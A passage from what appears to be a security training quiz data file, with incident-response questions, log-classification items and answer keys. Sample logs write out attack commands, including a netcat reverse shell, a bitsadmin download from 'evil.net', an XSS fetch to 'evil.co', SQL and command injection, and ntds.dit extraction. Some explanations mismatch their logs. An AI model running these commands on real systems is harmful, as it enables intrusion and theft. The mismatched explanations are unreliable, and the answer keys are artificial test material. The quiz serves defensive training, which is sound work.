      prompt: "A compromised Linux host has an active reverse shell to '203.0.113.19:9001', but the binary on disk was already deleted by the attacker ('(deleted)' in /proc/PID/exe). How can you recover the malware sample?",
      options: [
        "Copy the binary directly from '/proc/<PID>/exe' while the process is still running",
        "Reboot the server immediately",
        "Run 'apt update' to restore deleted binaries",
        "Inspect '/etc/fstab'"
      ],
      answer: "Copy the binary directly from '/proc/<PID>/exe' while the process is still running",
      why: "Linux keeps the inode open in memory as long as the process runs, allowing forensic recovery via '/proc/<PID>/exe'."
    },
    {
      prompt: "Your SOC receives an alert that a user's MFA push was approved after 18 rapid consecutive denied pushes at 2:15 AM. What attack succeeded?",
      options: [
        "MFA Fatigue / Push Bombing",
        "SIM Swapping",
        "Pass-the-Ticket",
        "BGP Hijacking"
      ],
      answer: "MFA Fatigue / Push Bombing",
      why: "Flooding a user's phone with push notifications until they tap 'Approve' out of frustration or confusion is MFA fatigue."
    },
    {
      prompt: "Which mitigation directly stops MFA Fatigue / Push Bombing attacks?",
      options: [
        "Enforcing FIDO2/WebAuthn passkeys or number-matching MFA prompts",
        "Reducing password expiration from 90 days to 60 days",
        "Hiding the company's VPN login portal URL",
        "Disabling VPN split-tunneling"
      ],
      answer: "Enforcing FIDO2/WebAuthn passkeys or number-matching MFA prompts",
      why: "Phishing-resistant FIDO2/passkeys and number matching prevent blind one-tap push approvals."
    },
    {
      prompt: "An attacker exploits a deserialization flaw in a Java application server to achieve Remote Code Execution (RCE). What is the safest architectural fix?",
      options: [
        "Avoid deserializing untrusted data; use safe data formats like JSON with strict schema validation",
        "Compress serialized Java objects with GZIP",
        "Increase JVM heap memory",
        "Change the HTTP Server header string"
      ],
      answer: "Avoid deserializing untrusted data; use safe data formats like JSON with strict schema validation",
      why: "Native binary deserialization of untrusted inputs allows gadget-chain code execution."
    },
    {
      prompt: "During an investigation, you find an attacker modified Windows registry key 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run'. What is their goal?",
      options: [
        "Persistence across user logons",
        "Disabling Windows Firewall logging",
        "Flushing the local DNS resolver cache",
        "Changing the system timezone"
      ],
      answer: "Persistence across user logons",
      why: "Entries under the CurrentVersion\\Run registry key execute automatically whenever a user logs in."
    },
    {
      prompt: "A cloud security posture tool flags an RDS database snapshot shared publicly ('all' AWS accounts). What happens if an attacker copies that snapshot?",
      options: [
        "They can restore it into their own AWS account and read the entire database",
        "Nothing—snapshots are read-only metadata without table rows",
        "AWS automatically blocks cross-account restores",
        "It only exposes table column names"
      ],
      answer: "They can restore it into their own AWS account and read the entire database",
      why: "A public unencrypted RDS snapshot lets anyone spin up a clone of your database in minutes."
    },
    {
      prompt: "An attacker compromises a VPN concentrator and steals active session cookies from memory, bypassing MFA. What must you do after patching the appliance?",
      options: [
        "Invalidate all active VPN sessions, rotate signing/encryption secrets, and force re-authentication",
        "Only restart the web UI front-end",
        "Ask users to clear their browser history",
        "Disable split DNS"
      ],
      answer: "Invalidate all active VPN sessions, rotate signing/encryption secrets, and force re-authentication",
      why: "Stolen session tokens remain valid until server-side session state and signing keys are rotated."
    },
    {
      prompt: "You notice a spike in HTTP 429 (Too Many Requests) responses on your search API, followed by HTTP 200 responses from rotating residential proxy IPs scraping your entire product catalog. What defense helps?",
      options: [
        "Bot management, behavioral rate-limiting, and API authentication tokens",
        "Disabling TLS 1.3",
        "Turning off WAF logging",
        "Increasing database connection timeouts"
      ],
      answer: "Bot management, behavioral rate-limiting, and API authentication tokens",
      why: "IP-only rate limits fail against distributed residential proxies; token/behavioral controls are needed."
    },
    {
      prompt: "A Windows workstation's hosts file ('C:\\Windows\\System32\\drivers\\etc\\hosts') was modified to point 'microsoftonline.com' to '198.51.100.210'. What is the effect?",
      options: [
        "Local DNS hijacking redirecting Microsoft 365 logins to an attacker's server",
        "Faster Office 365 single sign-on",
        "Automatic blocking of all phishing sites",
        "Enabling split-tunnel VPN routing"
      ],
      answer: "Local DNS hijacking redirecting Microsoft 365 logins to an attacker's server",
      why: "The local hosts file overrides DNS resolution, silently sending users to a credential harvester."
    },
    {
      prompt: "A security analyst finds 'vssadmin.exe', 'wbadmin.exe', and 'bcdedit.exe' executed in rapid succession on a file server. What does 'bcdedit /set {default} recoveryenabled no' do?",
      options: [
        "Disables Windows automatic startup repair to hinder ransomware recovery",
        "Enables faster boot times for SSDs",
        "Backs up the Master Boot Record",
        "Installs Hyper-V virtualization"
      ],
      answer: "Disables Windows automatic startup repair to hinder ransomware recovery",
      why: "Ransomware disables Windows Recovery Environment (WinRE) so administrators cannot easily boot into repair tools."
    },
    {
      prompt: "An attacker exploits a GraphQL API by sending deeply nested circular queries ('user { friends { friends { friends ... } } }') that crash the server's CPU. What attack is this?",
      options: [
        "Application-layer Denial of Service (GraphQL query depth abuse)",
        "SQL Injection",
        "ARP Spoofing",
        "Cross-Site Scripting"
      ],
      answer: "Application-layer Denial of Service (GraphQL query depth abuse)",
      why: "Unbounded nested GraphQL queries cause exponential backend database lookups and CPU exhaustion."
    },
    {
      prompt: "After a phishing incident, you need to purge the malicious email from all 1,200 employee mailboxes immediately. Which capability performs this?",
      options: [
        "Email security / M365 Content Search & Purge (SOAR remediation playbook)",
        "Flushing local DNS caches via Group Policy",
        "Rebooting the DHCP server",
        "Disabling port 443 on the perimeter firewall"
      ],
      answer: "Email security / M365 Content Search & Purge (SOAR remediation playbook)",
      why: "Clawing back delivered phishing messages across all mailboxes prevents additional users from clicking."
    },
    {
      prompt: "A developer accidentally commits an SSH private key ('id_rsa') to a private repository that 40 contractors have read access to. What is the proper remediation?",
      options: [
        "Generate a new SSH keypair, replace the public key on target servers, and revoke the old key",
        "Delete the file in a new commit and leave the old key active on servers",
        "Ask the 40 contractors not to look at the commit history",
        "Rename 'id_rsa' to 'notes.txt'"
      ],
      answer: "Generate a new SSH keypair, replace the public key on target servers, and revoke the old key",
      why: "Once a private key is exposed in Git history, it must be treated as compromised and rotated everywhere."
    },
    {
      prompt: "IDS alerts show outbound ICMP Echo Request packets from an internal host containing 1,400-byte payloads of encrypted data instead of standard ping padding. What is this?",
      options: [
        "ICMP tunneling / covert data exfiltration",
        "Normal path MTU discovery",
        "Windows Update peer-to-peer delivery",
        "ARP broadcast storm"
      ],
      answer: "ICMP tunneling / covert data exfiltration",
      why: "Encoding data inside ICMP ping payloads bypasses firewalls that allow outbound pings."
    },
    {
      prompt: "An attacker gains access to a Kubernetes cluster and reads Secrets across all namespaces using a compromised service account token. How should Kubernetes Secrets be hardened?",
      options: [
        "Enforce strict RBAC least privilege, encrypt Secrets at rest with KMS, and use external secret managers",
        "Store secrets in plain text inside ConfigMaps instead",
        "Grant 'cluster-admin' to all default service accounts",
        "Disable TLS on the kube-apiserver"
      ],
      answer: "Enforce strict RBAC least privilege, encrypt Secrets at rest with KMS, and use external secret managers",
      why: "Kubernetes Secrets are only base64-encoded by default and must be protected with RBAC and KMS encryption."
    },
    {
      prompt: "A user calls the helpdesk claiming to be a VP traveling abroad who lost their phone and needs MFA reset immediately to join a board call. What should the helpdesk do?",
      options: [
        "Follow strict out-of-band identity verification (video call / manager confirmation) before resetting MFA",
        "Reset MFA immediately so the VP isn't delayed",
        "Disable MFA permanently on the VP's account",
        "Email a temporary password to a personal Gmail address"
      ],
      answer: "Follow strict out-of-band identity verification (video call / manager confirmation) before resetting MFA",
      why: "Helpdesk social engineering is a primary initial-access method used by modern ransomware affiliates."
    },
    {
      prompt: "Web server logs show thousands of requests to '/wp-login.php' and '/xmlrpc.php' from a botnet on a static marketing site built with plain HTML/CSS. What is the risk level?",
      options: [
        "Opportunistic automated scanning noise (low risk if WordPress isn't even installed, though worth rate-limiting)",
        "Critical active database breach requiring immediate server shutdown",
        "Successful ransomware encryption of the static HTML files",
        "Active Kerberoasting on the web server"
      ],
      answer: "Opportunistic automated scanning noise (low risk if WordPress isn't even installed, though worth rate-limiting)",
      why: "Automated bots constantly spray WordPress paths across the entire IPv4 space regardless of tech stack."
    },
    {
      prompt: "An attacker exploits a race condition (TOCTOU) in a gift-card redemption API by sending 20 simultaneous requests to redeem a $50 balance 20 times. What control fixes this?",
      options: [
        "Database transactions with row-level locking / atomic idempotency keys",
        "Hiding the redeem button with CSS after one click",
        "Switching from JSON to XML",
        "Enabling CORS wildcard headers"
      ],
      answer: "Database transactions with row-level locking / atomic idempotency keys",
      why: "Atomic database locking ensures concurrent threads cannot read the same balance before it is decremented."
    },
    {
      prompt: "You discover an unauthorized browser extension installed across 30 corporate Chrome browsers that reads DOM contents on banking and SaaS login pages. How can IT prevent malicious extensions?",
      options: [
        "Enforce a browser extension allowlist via MDM / Group Policy",
        "Ask users to only install extensions with 5-star reviews",
        "Disable JavaScript across the entire internet",
        "Clear DNS cache every Friday"
      ],
      answer: "Enforce a browser extension allowlist via MDM / Group Policy",
      why: "Enterprise browser policies let administrators block all extensions except explicitly approved business tools."
    },
    {
      prompt: "During containment of an Active Directory breach, you reset the KRBTGT password once. Why do incident responders reset KRBTGT TWICE (at least 10 hours apart)?",
      options: [
        "AD stores the current and previous KRBTGT password hash; resetting twice invalidates both",
        "Active Directory ignores the first password reset command",
        "To synchronize NTP clocks across domain controllers",
        "It automatically uninstalls third-party EDR agents"
      ],
      answer: "AD stores the current and previous KRBTGT password hash; resetting twice invalidates both",
      why: "Because AD keeps two password histories for KRBTGT to avoid replication glitches, two resets are required to purge stolen hashes."
    },
    {
      prompt: "A SaaS vendor notifies you that their support portal was breached and API tokens for customer integrations may have been exposed. What is your FIRST action?",
      options: [
        "Rotate the API tokens connected to that vendor and audit logs for unauthorized API calls",
        "Delete your company's entire production database",
        "Ignore it because third-party breaches never affect customers",
        "Post your API keys on LinkedIn to test if they still work"
      ],
      answer: "Rotate the API tokens connected to that vendor and audit logs for unauthorized API calls",
      why: "Third-party vendor breaches require immediate credential rotation and log review for downstream impact."
    },
    {
      prompt: "EDR detects 'bitsadmin.exe /transfer myjob /download /priority high http://evil.net C:\\Temp\\a.exe'. What Windows feature is being abused?",
      options: [
        "Background Intelligent Transfer Service (BITS) for stealthy file download/persistence",
        "BitLocker full-disk encryption",
        "Windows Subsystem for Linux (WSL)",
        "Remote Desktop Gateway"
      ],
      answer: "Background Intelligent Transfer Service (BITS) for stealthy file download/persistence",
      why: "Attackers abuse BITS jobs to download payloads asynchronously and survive reboots."
    },
    {
      prompt: "An attacker compromises an unpatched Confluence server and installs a crypto-miner consuming 99% CPU. Why must you treat this as a full breach rather than just killing the miner process?",
      options: [
        "The initial RCE vulnerability remains open and attackers often sell access or drop secondary backdoors",
        "Crypto-miners permanently melt CPU silicon within 5 minutes",
        "Killing the process deletes the Linux kernel",
        "Miners automatically encrypt all S3 buckets on exit"
      ],
      answer: "The initial RCE vulnerability remains open and attackers often sell access or drop secondary backdoors",
      why: "A crypto-miner proves an attacker achieved remote code execution and could have pivoted deeper."
    },
    {
      prompt: "You find an attacker used 'ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\Temp\"' on a domain controller. What did they just extract?",
      options: [
        "A copy of the Active Directory database (ntds.dit) containing all domain password hashes",
        "The DHCP lease table for guest Wi-Fi",
        "IIS web server access logs",
        "Windows Update cache files"
      ],
      answer: "A copy of the Active Directory database (ntds.dit) containing all domain password hashes",
      why: "Abusing ntdsutil's Install From Media (IFM) feature creates a clean copy of ntds.dit for offline hash dumping."
    },
    {
      prompt: "A web developer enables 'Access-Control-Allow-Origin: *' along with 'Access-Control-Allow-Credentials: true' on an authenticated API. What risk does this create?",
      options: [
        "Malicious websites can make cross-origin requests reading sensitive authenticated user data",
        "It blocks legitimate mobile app users from logging in",
        "It disables HTTPS certificate validation",
        "It exposes local SSH private keys"
      ],
      answer: "Malicious websites can make cross-origin requests reading sensitive authenticated user data",
      why: "Overly permissive CORS policies allow hostile origins to read authenticated API responses."
    },
    {
      prompt: "Security alerts show a spike in DNS NXDOMAIN (non-existent domain) responses from a single workstation querying random 18-character '.xyz' domains. What is likely running on that host?",
      options: [
        "Malware using a Domain Generation Algorithm (DGA) to locate its C2 server",
        "A user mistyping URLs 500 times per minute",
        "Normal Windows Time synchronization",
        "Automated SSL certificate renewal"
      ],
      answer: "Malware using a Domain Generation Algorithm (DGA) to locate its C2 server",
      why: "DGA malware generates hundreds of pseudo-random domains daily, causing high NXDOMAIN spikes until it hits the active C2 domain."
    },
    {
      prompt: "An attacker gains access to a CI/CD pipeline and injects a step that prints masked GitHub Actions secrets to base64 in the public build log. What must happen immediately?",
      options: [
        "Revoke and rotate every secret accessible to that workflow and audit usage",
        "Delete the build log—once deleted, leaked secrets are safe",
        "Rename the GitHub branch",
        "Switch from YAML to JSON"
      ],
      answer: "Revoke and rotate every secret accessible to that workflow and audit usage",
      why: "Any secret printed (even encoded) in a CI log must be rotated immediately."
    },
    {
      prompt: "During an incident, your primary Windows domain controllers are encrypted, and you need to restore AD from backup. What critical step prevents re-introducing the attacker's backdoors?",
      options: [
        "Perform an authoritative restore from a backup dated BEFORE the initial compromise, then reset KRBTGT twice",
        "Restore yesterday's backup taken during the encryption phase",
        "Keep all existing Domain Admin passwords unchanged",
        "Disable Windows Firewall on the restored DC"
      ],
      answer: "Perform an authoritative restore from a backup dated BEFORE the initial compromise, then reset KRBTGT twice",
      why: "Restoring a pre-compromise clean backup and resetting KRBTGT prevents lingering persistence."
    },
    {
      prompt: "A user reports receiving a password reset SMS code they didn't request, followed by their phone suddenly losing cellular signal ('SOS Only'). What attack is happening?",
      options: [
        "SIM Swapping / carrier port-out hijack",
        "Bluetooth BlueBorne exploit",
        "Wi-Fi Evil Twin attack",
        "GPS spoofing"
      ],
      answer: "SIM Swapping / carrier port-out hijack",
      why: "Sudden loss of cellular service paired with MFA reset alerts signals an attacker ported the victim's phone number to a new SIM."
    },
    {
      prompt: "You discover an internal Git server is exposed to the internet without authentication, and threat intel shows it was indexed by Shodan 3 days ago. What do you assume?",
      options: [
        "All code, commit history, and hardcoded secrets in those repos have been scraped and compromised",
        "Nobody found it because the URL wasn't linked on Google",
        "Only the latest commit is visible to external scanners",
        "Shodan automatically patches exposed servers"
      ],
      answer: "All code, commit history, and hardcoded secrets in those repos have been scraped and compromised",
      why: "Internet-wide scanners and automated bots index and clone exposed services within hours."
    },
    {
      prompt: "A server is compromised via Server-Side Template Injection (SSTI) when user input '{{7*7}}' renders as '49' in a web page. Why is SSTI critical?",
      options: [
        "Attackers can break out of template sandboxes to achieve full Remote Code Execution (RCE)",
        "It only changes the font size on the page",
        "It deletes browser cookies for that single tab",
        "It causes a harmless 404 error"
      ],
      answer: "Attackers can break out of template sandboxes to achieve full Remote Code Execution (RCE)",
      why: "Template engines (Jinja2, Twig, Freemarker) can invoke underlying OS classes if user input is concatenated directly into templates."
    },
    {
      prompt: "Your team finishes a major incident response and realizes log retention on critical firewalls was only 48 hours, hiding the attacker's initial entry 10 days earlier. Where is this addressed?",
      options: [
        "Lessons Learned / Post-Incident Review to update logging architecture and retention policies",
        "Containment phase of the current ticket",
        "Deleting the remaining 48 hours of logs",
        "Disabling firewall alerts to save storage"
      ],
      answer: "Lessons Learned / Post-Incident Review to update logging architecture and retention policies",
      why: "Identifying visibility gaps and upgrading telemetry retention is a core output of Lessons Learned."
    },
    {
      prompt: "An attacker uses 'schtasks /create /tn \"WindowsUpdateCheck\" /tr \"C:\\ProgramData\\svchost.exe\" /sc onstart /ru SYSTEM' on a compromised host. What two tactics are combined here?",
      options: [
        "Persistence and Privilege Escalation (running as SYSTEM at startup) with Masquerading",
        "Reconnaissance and Resource Development",
        "Exfiltration and Defacement",
        "Credential Access and Packet Sniffing"
      ],
      answer: "Persistence and Privilege Escalation (running as SYSTEM at startup) with Masquerading",
      why: "Naming a binary 'svchost.exe' in ProgramData and scheduling it to run at boot as SYSTEM blends masquerading, persistence, and SYSTEM execution."
    }
  ],
  log: [
    {
      source: "Apache Access Log",
      log: `185.220.101.4 - - [20/Dec/2026:14:12:09 +0000] "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 4812`,
      options: [
        "SQL Injection Attempt",
        "Directory Traversal",
        "Normal Search Query",
        "Cross-Site Scripting (XSS)"
      ],
      answer: "SQL Injection Attempt",
      why: "The URL parameter injects 'UNION SELECT username,password FROM users--' to extract database credentials."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 09:00:01 web01 CRON[14210]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`,
      options: [
        "Normal Scheduled Cron Job",
        "Remote SSH Brute Force",
        "Kernel Panic / Crash",
        "Reverse Shell Connection"
      ],
      answer: "Normal Scheduled Cron Job",
      why: "Standard Linux cron daemon opening a routine scheduled session as root."
    },
    {
      source: "Nginx Access Log",
      log: `91.132.44.19 - - [20/Dec/2026:16:04:51 +0000] "GET /download?file=../../../../../../etc/passwd HTTP/1.1" 200 2190`,
      options: [
        "Directory / Path Traversal",
        "ARP Spoofing",
        "DNS Amplification",
        "Normal Static Asset Load"
      ],
      answer: "Directory / Path Traversal",
      why: "Repeated '../' sequences escape the web root to read '/etc/passwd' (and returned HTTP 200!)."
    },
    {
      source: "Windows Security Event Log (ID 4625)",
      log: `EventID=4625 | AccountName=Administrator | SourceIP=10.10.4.88 | LogonType=3 | FailureReason=Unknown user name or bad password (x340 in 60s)`,
      options: [
        "SMB / Network Password Brute Force",
        "Successful Interactive Desktop Login",
        "Group Policy Refresh",
        "Windows Defender Signature Update"
      ],
      answer: "SMB / Network Password Brute Force",
      why: "Event ID 4625 is a failed logon; 340 LogonType 3 (network) failures in 60 seconds indicates automated password guessing."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=10.20.5.14 DST=8.8.8.8 PROTO=UDP SPT=54122 DPT=53 ACTION=ALLOW BYTES=74`,
      options: [
        "Normal Outbound DNS Lookup",
        "Outbound RDP Exfiltration",
        "Inbound Port Scan",
        "ICMP Ping Flood"
      ],
      answer: "Normal Outbound DNS Lookup",
      why: "A tiny 74-byte UDP packet to 8.8.8.8 on port 53 is a routine DNS resolution request."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=45.33.12.90 method=POST uri=/comment body="user=<script>fetch('http://evil.co)<\/script>"`,
      options: [
        "Stored Cross-Site Scripting (XSS)",
        "LDAP Injection",
        "SYN Flood",
        "Valid HTML Formatting"
      ],
      answer: "Stored Cross-Site Scripting (XSS)",
      why: "Injecting a <script> tag that exfiltrates 'document.cookie' via POST is an XSS payload."
    },
    {
      source: "Windows Security Event Log (ID 1102)",
      log: `EventID=1102 | SubjectUserName=svc_backup | Message="The audit log was cleared."`,
      options: [
        "Defense Evasion / Anti-Forensics",
        "Normal Log Rotation",
        "User Password Reset",
        "Printer Spooler Restart"
      ],
      answer: "Defense Evasion / Anti-Forensics",
      why: "Event ID 1102 indicates someone manually wiped the Windows Security audit log to cover tracks."
    },
    {
      source: "Sysmon Process Creation (Event ID 1)",
      log: `ParentImage=C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE | Image=C:\\Windows\\System32\\cmd.exe | CommandLine=cmd.exe /c powershell -nop -w hidden -enc JABj...`,
      options: [
        "Malicious Office Macro Execution",
        "Normal Spellcheck Background Task",
        "Windows Update Installer",
        "PDF Export Routine"
      ],
      answer: "Malicious Office Macro Execution",
      why: "Microsoft Word spawning cmd.exe and a hidden, base64-encoded PowerShell window is classic macro malware."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 11:30:14 app02 sshd[9912]: Accepted publickey for ubuntu from 10.0.1.5 port 51922 ssh2: RSA SHA256:k8LmN...`,
      options: [
        "Authorized SSH Key Login",
        "Failed Root Password Attack",
        "Buffer Overflow Crash",
        "Unauthorized Telnet Session"
      ],
      answer: "Authorized SSH Key Login",
      why: "Standard public-key SSH authentication from an internal jump-host IP (10.0.1.5)."
    },
    {
      source: "Firewall Egress Log",
      log: `SRC=10.20.8.105 DST=198.51.100.77 PROTO=TCP SPT=49811 DPT=4444 ACTION=ALLOW BYTES=184920`,
      options: [
        "Suspicious Outbound C2 / Reverse Shell (Port 4444)",
        "Normal HTTPS Web Browsing",
        "Internal File Print Job",
        "NTP Time Sync"
      ],
      answer: "Suspicious Outbound C2 / Reverse Shell (Port 4444)",
      why: "Outbound traffic to an external IP on TCP 4444 (default Metasploit handler port) strongly indicates a reverse shell."
    },
    {
      source: "Apache Access Log",
      log: `10.1.2.40 - - [20/Dec/2026:12:00:05 +0000] "GET /healthz HTTP/1.1" 200 15 "-" "kube-probe/1.29"`,
      options: [
        "Normal Kubernetes Health Check",
        "Nikto Vulnerability Scan",
        "Command Injection",
        "Credential Stuffing"
      ],
      answer: "Normal Kubernetes Health Check",
      why: "Internal cluster IP querying '/healthz' with the 'kube-probe' user-agent is standard container orchestration health monitoring."
    },
    {
      source: "Web Access Log",
      log: `203.0.113.55 - - [20/Dec/2026:18:22:10 +0000] "GET /ping.php?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 312`,
      options: [
        "OS Command Injection Attempt",
        "Cross-Site Request Forgery",
        "Normal ICMP Ping Test",
        "SSL Handshake Timeout"
      ],
      answer: "OS Command Injection Attempt",
      why: "Using a semicolon ';' to chain 'cat /etc/shadow' onto a host parameter is OS command injection."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=StopLogging | userIdentity.arn=arn:aws:iam::123456789012:user/temp-contractor | sourceIPAddress=185.100.87.202`,
      options: [
        "Attacker Disabling Cloud Audit Trail",
        "Routine S3 Bucket Cleanup",
        "Auto-Scaling Group Scale-In",
        "Normal IAM Password Rotation"
      ],
      answer: "Attacker Disabling Cloud Audit Trail",
      why: "Calling CloudTrail 'StopLogging' blinds defenders to subsequent cloud actions—a critical severity event."
    },
    {
      source: "DNS Query Log",
      log: `client=10.15.2.9 query=github.com type=A response=140.82.112.6`,
      options: [
        "Normal Developer API DNS Resolution",
        "DGA Malware Beaconing",
        "DNS Zone Transfer Attack",
        "ARP Cache Poisoning"
      ],
      answer: "Normal Developer API DNS Resolution",
      why: "Standard A-record lookup for github.com resolving to GitHub's official IP space."
    },
    {
      source: "Web Access Log",
      log: `77.88.5.12 - - [20/Dec/2026:03:14:02 +0000] "GET /.env HTTP/1.1" 404 162 "-" "python-requests/2.31.0"`,
      options: [
        "Automated Recon Scanning for Exposed Secrets",
        "Normal Browser Favicon Request",
        "Internal Backup Script",
        "Valid OAuth Callback"
      ],
      answer: "Automated Recon Scanning for Exposed Secrets",
      why: "Automated Python bots scan web servers for '/.env' files hoping to steal database and API keys."
    },
    {
      source: "Windows Security Event Log (ID 4720)",
      log: `EventID=4720 | SubjectUserName=IIS_APPPOOL\\DefaultAppPool | TargetUserName=sysadmin_backup | Message="A user account was created."`,
      options: [
        "Web Shell Creating a Rogue Local Admin",
        "HR Onboarding Automation",
        "Windows Feature Update",
        "Normal User Password Change"
      ],
      answer: "Web Shell Creating a Rogue Local Admin",
      why: "An IIS web application pool account should never create new Windows user accounts; this indicates web server compromise."
    },
    {
      source: "Linux /var/log/syslog",
      log: `Dec 20 04:00:02 db01 systemd[1]: Starting Daily apt download activities...`,
      options: [
        "Normal Unattended Package Check",
        "Rootkit Kernel Module Load",
        "Data Exfiltration via FTP",
        "Fork Bomb DoS"
      ],
      answer: "Normal Unattended Package Check",
      why: "Routine Ubuntu/Debian systemd timer checking for package updates."
    },
    {
      source: "Proxy Outbound Log",
      log: `user=jdoe url=https://transfer.sh method=PUT bytes_out=492810240`,
      options: [
        "Large Unauthorized Data Exfiltration",
        "Normal Windows Telemetry",
        "Receiving an Email Attachment",
        "Zoom Video Call"
      ],
      answer: "Large Unauthorized Data Exfiltration",
      why: "Uploading a ~492 MB compressed archive ('finance_db_dump.7z') via HTTP PUT to a public file-sharing site indicates exfiltration."
    },
    {
      source: "SSH Auth Log",
      log: `Dec 20 19:45:11 bast01 sshd[3104]: Failed password for invalid user admin from 45.155.205.9 port 44192 ssh2`,
      options: [
        "External SSH Scan / Invalid User Probe",
        "Successful SFTP File Upload",
        "Local Console Reboot",
        "DHCP Lease Expiration"
      ],
      answer: "External SSH Scan / Invalid User Probe",
      why: "External IP attempting to log in as non-existent user 'admin' over SSH."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=cameryn | LogonType=2 | WorkstationName=CORP-LT-09 | Time=08:58:12`,
      options: [
        "Normal Interactive Workstation Login",
        "Pass-the-Hash Remote Attack",
        "Kerberoasting Ticket Request",
        "Audit Policy Tampering"
      ],
      answer: "Normal Interactive Workstation Login",
      why: "Event ID 4624 with LogonType 2 at 8:58 AM is a standard local keyboard/screen sign-in."
    }
    ,{
      source: "Kubernetes Audit Log",
      log: `{"verb":"create","objectRef":{"resource":"pods","namespace":"kube-system","name":"debug-priv"},"user":{"username":"system:serviceaccount:default:web-sa"},"requestObject":{"spec":{"hostPID":true,"containers":[{"securityContext":{"privileged":true}}]}}}`,
      options: [
        "Privileged Pod Creation / Container Escape Attempt",
        "Normal Horizontal Pod Autoscaler Scale-Up",
        "Routine CoreDNS ConfigMap Reload",
        "Scheduled etcd Snapshot Backup"
      ],
      answer: "Privileged Pod Creation / Container Escape Attempt",
      why: "A default namespace service account creating a privileged pod with 'hostPID: true' inside 'kube-system' is a classic cluster takeover vector."
    },
    {
      source: "Zeek DNS Log",
      log: `ts=1734730112.44 id.orig_h=10.12.4.19 id.resp_h=10.12.0.2 proto=udp query=wpad.corp.local qtype_name=A rcode_name=NXDOMAIN`,
      options: [
        "Normal Windows Proxy Auto-Discovery (WPAD) Query",
        "Active BGP Route Hijack",
        "SQL Injection over DNS",
        "Outbound Ransomware Key Exchange"
      ],
      answer: "Normal Windows Proxy Auto-Discovery (WPAD) Query",
      why: "Windows clients routinely query 'wpad.corp.local' on startup to check for proxy settings, often receiving NXDOMAIN if WPAD isn't deployed."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: Stealth:IAMUser/CloudTrailLoggingDisabled | Principal: arn:aws:iam::991028374650:user/dev-intern | RemoteIP: 185.220.102.8 (Tor Exit Node)`,
      options: [
        "Defense Evasion via Tor Exit Node",
        "Normal AWS Organizations Billing Sync",
        "Routine CloudFormation Stack Drift Check",
        "Automated S3 Glacier Archive Transition"
      ],
      answer: "Defense Evasion via Tor Exit Node",
      why: "Disabling CloudTrail logging from a Tor exit node IP is high-confidence malicious defense evasion."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734731002.11:884): arch=c000003e syscall=59 success=yes exit=0 comm="nc" exe="/usr/bin/nc.openbsd" a0="198.51.100.14" a1="443" a2="-e" a3="/bin/bash"`,
      options: [
        "Netcat Reverse Shell Spawning /bin/bash",
        "Normal HTTPS Curl Health Check",
        "Automated Logrotate Compression",
        "Local Systemd Journal Flush"
      ],
      answer: "Netcat Reverse Shell Spawning /bin/bash",
      why: "'syscall=59' (execve) executing 'nc -e /bin/bash' to an external IP is an interactive reverse shell."
    },
    {
      source: "Windows Security Event Log (ID 4769)",
      log: `EventID=4769 | ServiceName=MSSQLSvc/db-prod01.corp.local:1433 | TicketEncryptionType=0x17 (RC4-HMAC) | ClientAddress=10.20.9.44 (x38 in 2s)`,
      options: [
        "Kerberoasting Requesting RC4-Encrypted TGS Tickets",
        "Normal Workstation Group Policy Update",
        "Local BitLocker Recovery Key Backup",
        "Scheduled Windows Defender Quick Scan"
      ],
      answer: "Kerberoasting Requesting RC4-Encrypted TGS Tickets",
      why: "Requesting dozens of service tickets forcing weak RC4 encryption (0x17) in 2 seconds is a textbook Kerberoasting signature."
    },
    {
      source: "PostgreSQL Audit Log",
      log: `2026-12-20 15:11:04 UTC [4412]: user=app_readonly,db=orders LOG: statement: SELECT id, status, total FROM orders WHERE customer_id = $1;`,
      options: [
        "Normal Parameterized Application Query",
        "UNION-Based SQL Injection Dump",
        "Stacked Query Table Drop",
        "Privilege Escalation to Superuser"
      ],
      answer: "Normal Parameterized Application Query",
      why: "Standard read-only parameterized SQL query ('$1') fetching a single customer's orders."
    },
    {
      source: "Suricata IDS Alert",
      log: `[**] [1:2024897:4] ET EXPLOIT EternalBlue SMB Remote Code Execution Attempt [**] [Classification: Attempted Administrator Privilege Gain] [Priority: 1] {TCP} 10.40.2.15:49210 -> 10.40.2.88:445`,
      options: [
        "Internal Lateral Movement via SMBv1 Exploit (MS17-010)",
        "Normal Network Printer Discovery",
        "Routine NTP Time Synchronization",
        "Valid HTTPS API Webhook"
      ],
      answer: "Internal Lateral Movement via SMBv1 Exploit (MS17-010)",
      why: "One internal host firing MS17-010 (EternalBlue) SMB exploit packets at another internal IP indicates active lateral movement."
    },
    {
      source: "Nginx Access Log",
      log: `172.16.0.10 - - [20/Dec/2026:10:05:19 +0000] "GET /assets/app.8f92a1.js HTTP/1.1" 304 0 "https://company.com" "Mozilla/5.0"`,
      options: [
        "Normal Browser Cached Asset Validation (HTTP 304)",
        "JavaScript Supply-Chain Injection",
        "Directory Brute-Force Attack",
        "Server-Side Request Forgery"
      ],
      answer: "Normal Browser Cached Asset Validation (HTTP 304)",
      why: "HTTP 304 (Not Modified) for a hashed frontend JS bundle is routine browser caching."
    },
    {
      source: "Windows Security Event Log (ID 4698)",
      log: `EventID=4698 | SubjectUserName=CORP\\j.miller | TaskName=\\Microsoft\\Windows\\Maintenance\\WinSAT_Svc | Command=rundll32.exe C:\\ProgramData\\update.dll,DllMain`,
      options: [
        "Malicious Scheduled Task Persistence Masquerading as Windows Maintenance",
        "Legitimate Windows Experience Index Benchmark",
        "Standard Outlook Archive Cleanup",
        "Normal VPN Split-Tunnel Route Addition"
      ],
      answer: "Malicious Scheduled Task Persistence Masquerading as Windows Maintenance",
      why: "Creating a scheduled task pointing to a DLL in 'C:\\ProgramData' under a fake Windows Maintenance path is classic persistence."
    },
    {
